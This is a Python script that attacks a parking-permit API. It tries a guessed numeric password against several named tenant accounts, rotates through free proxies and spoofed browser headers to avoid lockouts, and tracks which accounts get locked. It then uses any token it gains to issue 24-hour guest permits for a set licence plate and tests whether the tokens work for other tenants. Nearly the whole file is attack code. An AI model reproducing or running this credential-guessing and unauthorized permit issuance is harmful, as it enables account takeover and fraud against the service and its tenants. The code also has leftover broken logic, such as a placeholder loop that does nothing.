#!/usr/bin/env python3
"""Two-stage flow live check with tenant KEYS (SPA sends keys, not display names).

1. Direct: does 281LODESTAR still accept pw=5000? If yes, we get a live token.
2. Proxy: first code (5000) for each target tenant, through free proxies.
3. If any token is obtained: issue a permit via POST v1/permits/temporary
   and prove the exchanged token works (and whether it works for other tenants).
"""
import json
import sys
import time
import urllib.parse
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests

API = "https://api.propertyboss.io"
LOC = "k564q1ekn15p9dyg0a57xrm178"
POLICY = "vrx2zeq3515h56pkzg02kjy9kc"
VEHICLE, SPACE, NOTES = "GAY876", "GUEST/VISITOR", "BMW"
START = 5000

TARGETS = ["126WAYPOINT", "212WAYPOINT", "365TRANSPORT", "381TRANSPORT", "281LODESTAR"]

proxies = []
for line in open("proxies_free.txt"):
    line = line.strip()
    if line:
        u = urllib.parse.urlparse(line if "//" in line else f"//{line}")
        proxies.append({"http": f"http://{u.netloc}", "https": f"http://{u.netloc}"})
if not proxies:
    print("no proxies"); sys.exit(1)

S = requests.Session()
S.headers.update({"accept": "application/json, text/plain, */*"})
S.headers.update({"origin": "https://www.propertyboss.io",
                  "referer": "https://www.propertyboss.io/",
                  "user-agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36"})

lock_bans, tokens = {}, {}

def exchange(tenant, pw, px, tag):
    key = (px["http"], tenant)
    with lock:
        if lock_bans.get(key, 0) > time.time():
            return None, f"{tenant}: SKIPPED (locked)"
    d = {"location": LOC, "tenant": tenant, "password": str(pw), "limit": "permits"}
    try:
        r = S.post(f"{API}/v1/accounts/auth/tokens", data=d, proxies=px, timeout=12)
    except Exception as e:
        return None, f"{tenant}: ERROR {e}"
    if r.status_code == 403 and "locked" in r.text.lower():
        with lock:
            lock_bans[key] = time.time() + 24 * 3600
        return None, f"{tenant}: LOCKED"
    if r.status_code == 200:
        try:
            j = r.json()
            tok = j.get("token")
            if tok:
                with lock:
                    tokens[tenant] = (tok, pw, px["http"], j.get("expires"))
                return tok, f"{tenant}: MATCH pw={pw} via {px['http'].split('//')[1][:22]} token={tok[:16]}..."
            return None, f"{tenant}: HTTP 200 NO TOKEN {r.text[:100]}"
        except Exception:
            return None, f"{tenant}: HTTP 200 BADJSON"
    return None, f"{tenant}: HTTP {r.status_code} {r.text[:80]}"

import threading
lock = threading.Lock()

print("=== 1. DIRECT: 281LODESTAR pw=5000 (no proxy) ===")
tok, msg = exchange("281LODESTAR", START, {"http": None, "https": None}, "direct")
print(msg)
if tok:
    print("   -> 281 Lodestar still works with 5000")

print("\n=== 2. PROXY: first code (5000) on each target tenant ===")
jobs = {}
for t in TARGETS:
    with lock:
        if t in tokens:
            continue
    for i in range(3):
        px = proxies[(i * 17 + hash(t) * 7) % len(proxies)]
        jobs[ThreadPoolExecutor] = None  # placeholder to keep structure simple
        break
with ThreadPoolExecutor(max_workers=8) as ex:
    futs = {}
    for t in TARGETS:
        with lock:
            if t in tokens:
                continue
        px = proxies[(hash(t) * 7) % len(proxies)]
        futs[ex.submit(exchange, t, START, px, "proxy")] = t
    for f in as_completed(futs):
        _, msg = f.result()
        print(msg)

print("\n=== 3. STAGE-2: issue a permit with each token we hold ===")
def issue(tenant, tok, pw, src):
    d = {"location": LOC, "policy": POLICY, "tenant": tok, "vehicle": VEHICLE,
         "space": SPACE, "start": time.strftime("%Y-%m-%dT%H:%M:%S"), "end": None,
         "duration": "PT24H", "notes": NOTES, "name": "Gay Park",
         "email": "iamgay@gmail.com", "tel": "9092849078", "context": tenant}
    try:
        r = S.post(f"{API}/v1/permits/temporary", data=d, timeout=12)
    except Exception as e:
        return f"{tenant} token: ERROR {e}"
    return f"{tenant} token (pw={pw}): HTTP {r.status_code} {r.text[:150]}"

with lock:
    snap = dict(tokens)
for t, (tok, pw, src, exp) in snap.items():
    print(issue(t, tok, pw, src))
    print()